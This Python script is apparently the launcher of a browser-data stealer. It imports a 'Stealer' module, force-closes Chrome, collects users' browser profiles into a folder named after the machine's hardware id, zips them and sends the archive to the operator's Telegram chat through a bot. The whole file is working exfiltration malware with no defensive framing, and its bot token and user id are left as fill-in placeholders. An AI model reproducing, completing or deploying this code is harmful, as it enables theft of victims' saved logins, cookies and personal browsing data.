import asyncio
from telegram import Bot
from telegram.constants import ParseMode

import shutil
import tempfile
import os
import uuid

from Stealer import UserManager

BOT_TOKEN: str = "<BOT TOKEN>"
USER_ID: int = "<YOUR USER ID (int)>"

async def main():
    print("Loading bot...")
    bot = Bot(token=BOT_TOKEN)
    
    print("Creating temp directory...")
    with tempfile.TemporaryDirectory() as temp_path:
        try:
            os.system("taskkill /f /im chrome.exe")
        except:
            pass

        path = os.path.join(temp_path, f"PC {uuid.getnode()}")
        
        user_manager = UserManager.get()
        user_manager.save(path)

        caption = "\n".join([f"<b>{user.user_name}</b> ({len(user.profiles)} profiles):\n{"\n".join([f". {profile.name} ({profile.profile_name})" for profile in user.profiles])}" for user in user_manager.users])
        
        print("Making archive...")
        zip_path = shutil.make_archive(path, "zip", path)

        print("Sending archive...")
        with open(zip_path, "rb") as zip:
            await bot.send_document(chat_id=USER_ID, document=zip, caption=caption, parse_mode=ParseMode.HTML)

        
if __name__ == "__main__":
    # Run
    asyncio.run(main())